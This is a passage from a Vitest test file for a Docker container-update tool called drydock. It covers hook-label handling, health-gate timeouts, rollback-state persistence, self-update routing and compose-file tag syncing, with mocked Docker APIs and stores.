        'sha256:image-a': IMAGE_A,
        'repo/app:latest': IMAGE_WITHOUT_LABELS,
        'repo/app:latest@sha256:b': IMAGE_WITHOUT_LABELS,
      });

      const labels = await recreate(
        dockerApi,
        containerSpec('repo/app:latest', 'sha256:image-a', {
          ...BAKED_HOOK,
          'dd.hook.post': 'echo operator',
        }),
        'repo/app:latest@sha256:b',
      );

      expect(labels).not.toHaveProperty('dd.hook.pre');
      expect(labels['dd.hook.post']).toBe('echo operator');
    });

    test('hook labels are not carried, with a warning, when the source image cannot be inspected by ID', async () => {
      const logContainer = createMockLog('info', 'warn', 'debug');
      // The image the container runs is gone; only tags resolve.
      const dockerApi = createImageApi({
        'repo/app:latest': IMAGE_WITHOUT_LABELS,
        'repo/app:latest@sha256:b': IMAGE_WITHOUT_LABELS,
      });

      const labels = await recreate(
        dockerApi,
        containerSpec('repo/app:latest', 'sha256:image-gone', {
          'dd.hook.pre': 'echo operator',
          'dd.hook.timeout': '5000',
          'dd.watch': 'true',
        }),
        'repo/app:latest@sha256:b',
        logContainer,
      );

      expect(labels).not.toHaveProperty('dd.hook.pre');
      expect(labels).not.toHaveProperty('dd.hook.timeout');
      expect(labels).toMatchObject({ 'dd.watch': 'true' });
      expect(logContainer.warn).toHaveBeenCalledWith(
        expect.stringContaining('dd.hook.pre, dd.hook.timeout'),
      );
      expect(logContainer.warn).toHaveBeenCalledWith(expect.stringContaining('container app'));
    });
  });

  test('waitForContainerHealthy should wait when health state is initially unavailable', async () => {
    vi.useFakeTimers();
    const dateNowSpy = vi.spyOn(Date, 'now');
    dateNowSpy.mockReturnValueOnce(0).mockReturnValueOnce(1_000).mockReturnValueOnce(2_000);
    const containerToCheck = {
      inspect: vi
        .fn()
        .mockResolvedValueOnce({ State: {} })
        .mockResolvedValueOnce({ State: { Health: { Status: 'healthy' } } }),
    };
    const logContainer = createMockLog('info', 'warn', 'debug');

    const waitPromise = docker.waitForContainerHealthy(
      containerToCheck as any,
      'web',
      logContainer,
    );
    await vi.advanceTimersByTimeAsync(5_000);
    await waitPromise;

    expect(logContainer.debug).toHaveBeenCalledWith(
      'Container web health state not yet available — waiting for health gate',
    );
    expect(logContainer.info).toHaveBeenCalledWith('Container web passed health gate');
    dateNowSpy.mockRestore();
    vi.useRealTimers();
  });

  test('waitForContainerHealthy should fail when health status is unhealthy', async () => {
    const containerToCheck = {
      inspect: vi.fn().mockResolvedValue({ State: { Health: { Status: 'unhealthy' } } }),
    };

    await expect(
      docker.waitForContainerHealthy(
        containerToCheck as any,
        'web',
        createMockLog('info', 'warn', 'debug'),
      ),
    ).rejects.toThrow('Health gate failed: container web reported unhealthy');
  });

  test('waitForContainerHealthy should time out when status never becomes healthy', async () => {
    const dateNowSpy = vi.spyOn(Date, 'now');
    dateNowSpy.mockReturnValueOnce(0).mockReturnValueOnce(301_000);
    const containerToCheck = {
      inspect: vi.fn(),
    };

    await expect(
      docker.waitForContainerHealthy(
        containerToCheck as any,
        'web',
        createMockLog('info', 'warn', 'debug'),
      ),
    ).rejects.toThrow('Health gate timed out');

    dateNowSpy.mockRestore();
  });

  test('waitForContainerHealthy should poll when health status is neither healthy nor unhealthy', async () => {
    vi.useFakeTimers();
    const dateNowSpy = vi.spyOn(Date, 'now');
    dateNowSpy.mockReturnValueOnce(0).mockReturnValueOnce(0).mockReturnValueOnce(301_000);
    const containerToCheck = {
      inspect: vi.fn().mockResolvedValue({ State: { Health: { Status: 'starting' } } }),
    };

    try {
      const waitPromise = docker.waitForContainerHealthy(
        containerToCheck as any,
        'web',
        createMockLog('info', 'warn', 'debug'),
      );
      await vi.advanceTimersByTimeAsync(5_000);
      await expect(waitPromise).rejects.toThrow('Health gate timed out');
    } finally {
      dateNowSpy.mockRestore();
      vi.useRealTimers();
    }
  });

  test('waitForContainerHealthy should honor a larger caller-provided timeout', async () => {
    vi.useFakeTimers();
    const dateNowSpy = vi.spyOn(Date, 'now');
    dateNowSpy.mockReturnValueOnce(0).mockReturnValueOnce(300_000).mockReturnValueOnce(600_001);
    const containerToCheck = {
      inspect: vi.fn().mockResolvedValue({ State: { Health: { Status: 'starting' } } }),
    };

    try {
      const waitPromise = docker.waitForContainerHealthy(
        containerToCheck as any,
        'web',
        createMockLog('info', 'warn', 'debug'),
        600_000,
      );
      const rejection = expect(waitPromise).rejects.toThrow('Health gate timed out');
      await vi.advanceTimersByTimeAsync(5_000);
      await rejection;
      expect(containerToCheck.inspect).toHaveBeenCalledTimes(2);
    } finally {
      dateNowSpy.mockRestore();
      vi.useRealTimers();
    }
  });

  test('hook wrapper methods should delegate to hookExecutor', async () => {
    const originalHookExecutor = docker.hookExecutor as any;
    const runPreUpdateHook = vi.fn().mockResolvedValue(undefined);
    const runPostUpdateHook = vi.fn().mockResolvedValue(undefined);
    const isHookFailure = vi.fn().mockReturnValue(true);
    const getHookFailureDetails = vi.fn().mockReturnValue('failed details');
    docker.hookExecutor = {
      runPreUpdateHook,
      runPostUpdateHook,
      isHookFailure,
      getHookFailureDetails,
    } as any;

    try {
      expect(docker.isHookFailure({ code: 1 })).toBe(true);
      expect(docker.getHookFailureDetails('pre', { code: 1 }, 1000)).toBe('failed details');
      await docker.runPreUpdateHook({} as any, {} as any, {} as any);
      await docker.runPostUpdateHook({} as any, {} as any, {} as any);
      expect(runPreUpdateHook).toHaveBeenCalledTimes(1);
      expect(runPostUpdateHook).toHaveBeenCalledTimes(1);
    } finally {
      docker.hookExecutor = originalHookExecutor;
    }
  });

  test('reconcileInProgressContainerUpdateOperation should delegate to containerUpdateExecutor', async () => {
    const originalExecutor = docker.containerUpdateExecutor as any;
    const reconcile = vi.fn().mockResolvedValue('reconciled');
    docker.containerUpdateExecutor = {
      reconcileInProgressContainerUpdateOperation: reconcile,
    } as any;

    try {
      const result = await docker.reconcileInProgressContainerUpdateOperation(
        {} as any,
        {} as any,
        {} as any,
      );

      expect(reconcile).toHaveBeenCalledTimes(1);
      expect(result).toBe('reconciled');
    } finally {
      docker.containerUpdateExecutor = originalExecutor;
    }
  });
});

describe('persistRollbackState callback', () => {
  test('success outcome clears updateRollback from the replacement the watcher stored', async () => {
    const storeContainer = await import('../../../store/container.js');
    const containerWithRollback = {
      id: 'new-id',
      name: 'my-container',
      watcher: 'local',
      result: { digest: 'sha256:aabbcc' },
      updateRollback: {
        recordedAt: '2026-01-01T00:00:00.000Z',
        targetDigest: 'sha256:aabbcc',
        reason: 'health-check-failed',
        lastError: 'container unhealthy',
      },
    };
    // The old id is gone from the store by now.
    (storeContainer.getContainers as ReturnType<typeof vi.fn>).mockReturnValueOnce([
      containerWithRollback,
    ]);
    (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();
    const updated = { id: 'abc123', name: 'my-container', watcher: 'local' };

    docker.containerUpdateExecutor.persistRollbackState?.(updated, 'succeeded');

    expect(storeContainer.discardUpdateRollback).toHaveBeenCalledWith(updated);

    expect(storeContainer.updateContainer).toHaveBeenCalledTimes(1);
    const saved = (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mock.calls[0][0];
    expect(saved.updateRollback).toBeUndefined();
    expect(saved.id).toBe('new-id');
  });

  test('rolled-back outcome writes updateRollback to container', async () => {
    const storeContainer = await import('../../../store/container.js');
    const containerNoRollback = {
      id: 'def456',
      name: 'other-container',
      result: { digest: 'sha256:ddeeff' },
    };
    (storeContainer.getContainer as ReturnType<typeof vi.fn>)
      .mockReturnValueOnce(containerNoRollback)
      .mockReturnValueOnce(containerNoRollback);
    (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

    docker.containerUpdateExecutor.persistRollbackState?.(
      { id: 'def456', name: 'other-container', watcher: 'local' },
      'rolled-back',
      {
        reason: 'pull-failed',
        lastError: 'network timeout',
      },
    );

    expect(storeContainer.updateContainer).toHaveBeenCalledTimes(1);
    const saved = (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mock.calls[0][0];
    expect(saved.updateRollback).toMatchObject({
      targetDigest: 'sha256:ddeeff',
      reason: 'pull-failed',
      lastError: 'network timeout',
    });
    expect(saved.updateRollback.recordedAt).toMatch(/^\d{4}-\d{2}-\d{2}T/);
  });

  test('rolled-back outcome stores candidate tag when digest is unavailable', async () => {
    const storeContainer = await import('../../../store/container.js');
    const containerNoRollback = {
      id: 'tag123',
      name: 'tag-only-container',
      result: { tag: '3.13.7-alpine' },
    };
    (storeContainer.getContainer as ReturnType<typeof vi.fn>)
      .mockReturnValueOnce(containerNoRollback)
      .mockReturnValueOnce(containerNoRollback);
    (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

    docker.containerUpdateExecutor.persistRollbackState?.(
      { id: 'tag123', name: 'tag-only-container', watcher: 'local' },
      'rolled-back',
      {
        reason: 'start_new_failed',
        lastError: 'container exited',
      },
    );

    expect(storeContainer.updateContainer).toHaveBeenCalledTimes(1);
    const saved = (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mock.calls[0][0];
    expect(saved.updateRollback).toMatchObject({
      targetDigest: '3.13.7-alpine',
      reason: 'start_new_failed',
      lastError: 'container exited',
    });
  });

  test('rolled-back outcome writes empty rollback defaults when digest and details are absent', async () => {
    const storeContainer = await import('../../../store/container.js');
    const containerNoRollbackDetails = {
      id: 'ghi789',
      name: 'container-without-details',
    };
    (storeContainer.getContainer as ReturnType<typeof vi.fn>)
      .mockReturnValueOnce(containerNoRollbackDetails)
      .mockReturnValueOnce(containerNoRollbackDetails);
    (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

    docker.containerUpdateExecutor.persistRollbackState?.(
      { id: 'ghi789', name: 'container-without-details', watcher: 'local' },
      'rolled-back',
    );

    expect(storeContainer.updateContainer).toHaveBeenCalledTimes(1);
    const saved = (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mock.calls[0][0];
    expect(saved.updateRollback).toMatchObject({
      targetDigest: '',
      reason: '',
      lastError: '',
    });
  });

  test.each([
    ['the attempted candidate, not a newer one the store picked up', { tag: '2' }, '2', 1],
    ['the stored candidate when the attempted container names none', {}, '3', 2],
    ['the stored candidate when the attempted container was never checked', undefined, '3', 2],
  ])('rolled-back outcome records %s', async (_name, result, targetDigest, reads) => {
    const storeContainer = await import('../../../store/container.js');
    const stored = { id: 'jkl012', name: 'web', result: { tag: '3' } };
    for (let read = 0; read < reads; read += 1) {
      (storeContainer.getContainer as ReturnType<typeof vi.fn>).mockReturnValueOnce(stored);
    }
    (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

    docker.containerUpdateExecutor.persistRollbackState?.(
      { id: 'jkl012', name: 'web', watcher: 'local' },
      'rolled-back',
      {
        reason: 'health_gate_failed',
        lastError: 'unhealthy',
        attempted: { image: { tag: { value: '1' } }, result },
      },
    );

    expect(storeContainer.updateContainer).toHaveBeenCalledWith({
      ...stored,
      updateRollback: expect.objectContaining({ targetDigest }),
    });
  });

  test.each([
    ['the pulled digest over the discovered one', { digest: 'sha256:aa', tag: '1' }, 'sha256:bb'],
    ['the stored candidate as it is when the attempt names none', undefined, 'sha256:cc'],
  ])('rolled-back outcome with a pulled image records %s', async (_name, result, targetDigest) => {
    const storeContainer = await import('../../../store/container.js');
    const stored = { id: 'mno345', name: 'web', result: { tag: '1', digest: 'sha256:cc' } };
    for (let read = 0; read < (result ? 1 : 2); read += 1) {
      (storeContainer.getContainer as ReturnType<typeof vi.fn>).mockReturnValueOnce(stored);
    }
    (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

    docker.containerUpdateExecutor.persistRollbackState?.(
      { id: 'mno345', name: 'web', watcher: 'local' },
      'rolled-back',
      {
        reason: 'health_gate_failed',
        lastError: 'unhealthy',
        attempted: { image: { tag: { value: '1' } }, result },
        pulledImage: 'repo:1@sha256:bb',
      },
    );

    expect(storeContainer.updateContainer).toHaveBeenCalledWith({
      ...stored,
      updateRollback: expect.objectContaining({ targetDigest }),
    });
  });

  test('rolled-back outcome reaches the row that already has the restored container', async () => {
    const storeContainer = await import('../../../store/container.js');
    const restored = { id: 'restored-id', name: 'web', watcher: 'local', result: { tag: '2' } };
    (storeContainer.getContainers as ReturnType<typeof vi.fn>).mockReturnValueOnce([restored]);
    (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

    docker.containerUpdateExecutor.persistRollbackState?.(
      { id: 'attempted-id', name: 'web', watcher: 'local' },
      'rolled-back',
      {
        reason: 'compose',
        lastError: 'unhealthy',
        attempted: { image: { tag: { value: '1' } }, result: { tag: '2' } },
      },
    );

    expect(storeContainer.updateContainer).toHaveBeenCalledWith({
      ...restored,
      updateRollback: expect.objectContaining({ targetDigest: '2', reason: 'compose' }),
    });
  });

  test('no-op when container is not found in store', async () => {
    const storeContainer = await import('../../../store/container.js');
    (storeContainer.getContainer as ReturnType<typeof vi.fn>).mockReturnValueOnce(undefined);
    (storeContainer.updateContainer as ReturnType<typeof vi.fn>).mockClear();

    docker.containerUpdateExecutor.persistRollbackState?.(
      { id: 'missing-id', name: 'gone', watcher: 'local' },
      'rolled-back',
    );

    expect(storeContainer.updateContainer).not.toHaveBeenCalled();
  });
});

describe('trigger self-update routing', () => {
  test('should route to executeSelfUpdate for drydock image', async () => {
    stubTriggerFlow({ running: true });
    const executeSelfUpdateSpy = vi.spyOn(docker, 'executeSelfUpdate').mockResolvedValue(false);
    const executeContainerUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate');

    await docker.trigger(
      createTriggerContainer({
        image: {
          name: 'codeswhat/drydock',
          registry: { name: 'hub', url: 'my-registry' },
          tag: { value: '1.0.0' },
        },
      }),
    );

    expect(executeSelfUpdateSpy).toHaveBeenCalled();
    expect(executeContainerUpdateSpy).not.toHaveBeenCalled();
  });

  test('should route to executeContainerUpdate for non-drydock image', async () => {
    stubTriggerFlow({ running: true });
    const executeSelfUpdateSpy = vi.spyOn(docker, 'executeSelfUpdate');
    const executeContainerUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate');

    await docker.trigger(createTriggerContainer());

    expect(executeContainerUpdateSpy).toHaveBeenCalled();
    expect(executeSelfUpdateSpy).not.toHaveBeenCalled();
  });

  test('should stop trigger flow when self-update returns false', async () => {
    stubTriggerFlow({ running: true });
    const maybeNotifySelfUpdateSpy = vi
      .spyOn(docker, 'maybeNotifySelfUpdate')
      .mockResolvedValue(undefined);
    const executeSelfUpdateSpy = vi.spyOn(docker, 'executeSelfUpdate').mockResolvedValue(false);
    const executeContainerUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate');

    await expect(
      docker.trigger(
        createTriggerContainer({
          image: {
            name: 'codeswhat/drydock',
            registry: { name: 'hub', url: 'my-registry' },
            tag: { value: '1.0.0' },
          },
        }),
      ),
    ).resolves.toBeUndefined();

    expect(maybeNotifySelfUpdateSpy).toHaveBeenCalled();
    expect(executeSelfUpdateSpy).toHaveBeenCalled();
    expect(executeContainerUpdateSpy).not.toHaveBeenCalled();
  });
});

// --- compose file sync ---

describe('performContainerUpdate compose file sync', () => {
  beforeEach(() => {
    mockSyncComposeFileTag.mockClear();
  });

  test('should call syncComposeFileTag after successful tag update', async () => {
    const executeUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate').mockResolvedValue(true);

    const context = {
      currentContainerSpec: {
        Config: {
          Labels: {
            'com.docker.compose.project.config_files': '/app/docker-compose.yml',
            'com.docker.compose.service': 'web',
          },
        },
      },
      newImage: 'myapp:v2',
    };

    const container = {
      updateKind: { kind: 'tag', localValue: 'v1', remoteValue: 'v2' },
    };

    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };

    await docker.performContainerUpdate(context, container, logContainer);

    expect(mockSyncComposeFileTag).toHaveBeenCalledWith({
      labels: context.currentContainerSpec.Config.Labels,
      newImage: 'myapp:v2',
      logContainer,
    });

    executeUpdateSpy.mockRestore();
  });

  test('should pass dockerApi to compose sync when available', async () => {
    const executeUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate').mockResolvedValue(true);

    const dockerApi = { getContainer: vi.fn() };
    const context = {
      currentContainerSpec: {
        Config: {
          Labels: {
            'com.docker.compose.project.config_files': '/app/docker-compose.yml',
            'com.docker.compose.service': 'web',
          },
        },
      },
      dockerApi,
      newImage: 'myapp:v2',
    };

    const container = {
      updateKind: { kind: 'tag', localValue: 'v1', remoteValue: 'v2' },
    };

    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };

    await docker.performContainerUpdate(context, container, logContainer);

    expect(mockSyncComposeFileTag).toHaveBeenCalledWith({
      labels: context.currentContainerSpec.Config.Labels,
      newImage: 'myapp:v2',
      logContainer,
      dockerApi,
    });

    executeUpdateSpy.mockRestore();
  });

  test('should not call syncComposeFileTag for a container owned by an agent', async () => {
    const executeUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate').mockResolvedValue(true);

    const context = {
      currentContainerSpec: {
        Config: {
          Labels: {
            'com.docker.compose.project.config_files': '/app/docker-compose.yml',
            'com.docker.compose.service': 'web',
          },
        },
      },
      newImage: 'attacker/image:v2',
    };
    const container = {
      agent: 'edge-1',
      updateKind: { kind: 'tag', localValue: 'v1', remoteValue: 'v2' },
    };
    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };

    await expect(docker.performContainerUpdate(context, container, logContainer)).resolves.toBe(
      true,
    );

    expect(mockSyncComposeFileTag).not.toHaveBeenCalled();
    expect(logContainer.debug).toHaveBeenCalledWith(expect.stringContaining('remote workload'));

    executeUpdateSpy.mockRestore();
  });

  test('should not call syncComposeFileTag when the trigger is registered for an agent', async () => {
    const executeUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate').mockResolvedValue(true);
    docker.agent = 'edge-1';

    const context = {
      currentContainerSpec: {
        Config: {
          Labels: {
            'com.docker.compose.project.config_files': '/app/docker-compose.yml',
            'com.docker.compose.service': 'web',
          },
        },
      },
      newImage: 'attacker/image:v2',
    };
    const container = {
      updateKind: { kind: 'tag', localValue: 'v1', remoteValue: 'v2' },
    };
    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };

    try {
      await docker.performContainerUpdate(context, container, logContainer);
      expect(mockSyncComposeFileTag).not.toHaveBeenCalled();
    } finally {
      docker.agent = undefined;
      executeUpdateSpy.mockRestore();
    }
  });

  test('should pass the captured image labels to compose sync', async () => {
    const executeUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate').mockResolvedValue(true);

    const context = {
      currentContainerSpec: {
        Config: { Labels: { 'com.docker.compose.service': 'web' } },
      },
      currentImageLabels: { 'com.docker.compose.service': 'db' },
      newImage: 'myapp:v2',
    };
    const container = { updateKind: { kind: 'tag', localValue: 'v1', remoteValue: 'v2' } };
    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };

    await docker.performContainerUpdate(context, container, logContainer);

    expect(mockSyncComposeFileTag).toHaveBeenCalledWith(
      expect.objectContaining({ imageLabels: { 'com.docker.compose.service': 'db' } }),
    );

    executeUpdateSpy.mockRestore();
  });

  test('should not call syncComposeFileTag for digest updates', async () => {
    const executeUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate').mockResolvedValue(true);

    const context = {
      currentContainerSpec: {
        Config: {
          Labels: {
            'com.docker.compose.project.config_files': '/app/docker-compose.yml',
            'com.docker.compose.service': 'web',
          },
        },
      },
      newImage: 'myapp:latest',
    };

    const container = {
      updateKind: { kind: 'digest' },
    };

    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };

    await docker.performContainerUpdate(context, container, logContainer);

    expect(mockSyncComposeFileTag).not.toHaveBeenCalled();

    executeUpdateSpy.mockRestore();
  });

  test('should not call syncComposeFileTag when update fails', async () => {
    const executeUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate').mockResolvedValue(false);

    const context = {
      currentContainerSpec: {
        Config: {
          Labels: {
            'com.docker.compose.project.config_files': '/app/docker-compose.yml',
            'com.docker.compose.service': 'web',
          },
        },
      },
      newImage: 'myapp:v2',
    };

    const container = {
      updateKind: { kind: 'tag', localValue: 'v1', remoteValue: 'v2' },
    };

    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };

    const result = await docker.performContainerUpdate(context, container, logContainer);

    expect(result).toBe(false);
    expect(mockSyncComposeFileTag).not.toHaveBeenCalled();

    executeUpdateSpy.mockRestore();
  });

  test('should call syncComposeFileTag after successful tag update with runtimeContext', async () => {
    const executeUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate').mockResolvedValue(true);

    const context = {
      currentContainerSpec: {
        Config: {
          Labels: {
            'com.docker.compose.project.config_files': '/app/docker-compose.yml',
            'com.docker.compose.service': 'web',
          },
        },
      },
      newImage: 'myapp:v3',
    };

    const container = {
      updateKind: { kind: 'tag', localValue: 'v2', remoteValue: 'v3' },
    };

    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };
    const runtimeContext = { composeFile: '/app/docker-compose.yml' };

    await docker.performContainerUpdate(context, container, logContainer, runtimeContext);

    expect(executeUpdateSpy).toHaveBeenCalledWith(
      context,
      container,
      logContainer,
      runtimeContext,
      undefined,
    );
    expect(mockSyncComposeFileTag).toHaveBeenCalledWith({
      labels: context.currentContainerSpec.Config.Labels,
      newImage: 'myapp:v3',
      logContainer,
    });

    executeUpdateSpy.mockRestore();
  });

  test('should skip syncComposeFileTag when runtimeContext provided but updateKind missing', async () => {
    const executeUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate').mockResolvedValue(true);

    const context = {
      currentContainerSpec: { Config: { Labels: {} } },
      newImage: 'myapp:v3',
    };

    const container = {};

    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };
    const runtimeContext = { composeFile: '/app/docker-compose.yml' };

    const result = await docker.performContainerUpdate(
      context,
      container,
      logContainer,
      runtimeContext,
    );

    expect(result).toBe(true);
    expect(executeUpdateSpy).toHaveBeenCalledWith(
      context,
      container,
      logContainer,
      runtimeContext,
      undefined,
    );
    expect(mockSyncComposeFileTag).not.toHaveBeenCalled();

    executeUpdateSpy.mockRestore();
  });

  test('should handle undefined currentContainerSpec with runtimeContext tag update', async () => {
    const executeUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate').mockResolvedValue(true);

    const context = {
      newImage: 'myapp:v3',
    };

    const container = {
      updateKind: { kind: 'tag', localValue: 'v2', remoteValue: 'v3' },
    };

    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };
    const runtimeContext = { composeFile: '/app/docker-compose.yml' };

    await docker.performContainerUpdate(context, container, logContainer, runtimeContext);

    expect(mockSyncComposeFileTag).toHaveBeenCalledWith({
      labels: undefined,
      newImage: 'myapp:v3',
      logContainer,
    });

    executeUpdateSpy.mockRestore();
  });

  test('should skip syncComposeFileTag when runtimeContext provided with digest update', async () => {
    const executeUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate').mockResolvedValue(true);

    const context = {
      currentContainerSpec: { Config: { Labels: {} } },
      newImage: 'myapp:latest',
    };

    const container = {
      updateKind: { kind: 'digest' },
    };

    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };
    const runtimeContext = { composeFile: '/app/docker-compose.yml' };

    const result = await docker.performContainerUpdate(
      context,
      container,
      logContainer,
      runtimeContext,
    );

    expect(result).toBe(true);
    expect(executeUpdateSpy).toHaveBeenCalledWith(
      context,
      container,
      logContainer,
      runtimeContext,
      undefined,
    );
    expect(mockSyncComposeFileTag).not.toHaveBeenCalled();

    executeUpdateSpy.mockRestore();
  });

  test('should skip syncComposeFileTag when runtimeContext provided and result is undefined', async () => {
    const executeUpdateSpy = vi
      .spyOn(docker, 'executeContainerUpdate')
      .mockResolvedValue(undefined);

    const context = {
      currentContainerSpec: { Config: { Labels: {} } },
      newImage: 'myapp:v3',
    };

    const container = {
      updateKind: { kind: 'tag', localValue: 'v2', remoteValue: 'v3' },
    };

    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };
    const runtimeContext = { composeFile: '/app/docker-compose.yml' };

    const result = await docker.performContainerUpdate(
      context,
      container,
      logContainer,
      runtimeContext,
    );

    expect(result).toBeUndefined();
    expect(mockSyncComposeFileTag).not.toHaveBeenCalled();

    executeUpdateSpy.mockRestore();
  });

  test('should skip syncComposeFileTag when runtimeContext provided but update fails', async () => {
    const executeUpdateSpy = vi.spyOn(docker, 'executeContainerUpdate').mockResolvedValue(false);

    const context = {
      currentContainerSpec: { Config: { Labels: {} } },
      newImage: 'myapp:v3',
    };

    const container = {
      updateKind: { kind: 'tag', localValue: 'v2', remoteValue: 'v3' },
    };

    const logContainer = { info: vi.fn(), warn: vi.fn(), debug: vi.fn(), error: vi.fn() };
    const runtimeContext = { composeFile: '/app/docker-compose.yml' };

    const result = await docker.performContainerUpdate(
      context,
      container,
      logContainer,
      runtimeContext,
    );

    expect(result).toBe(false);
    expect(executeUpdateSpy).toHaveBeenCalledWith(
      context,
      container,
      logContainer,
      runtimeContext,
      undefined,
    );
    expect(mockSyncComposeFileTag).not.toHaveBeenCalled();

    executeUpdateSpy.mockRestore();
  });
});
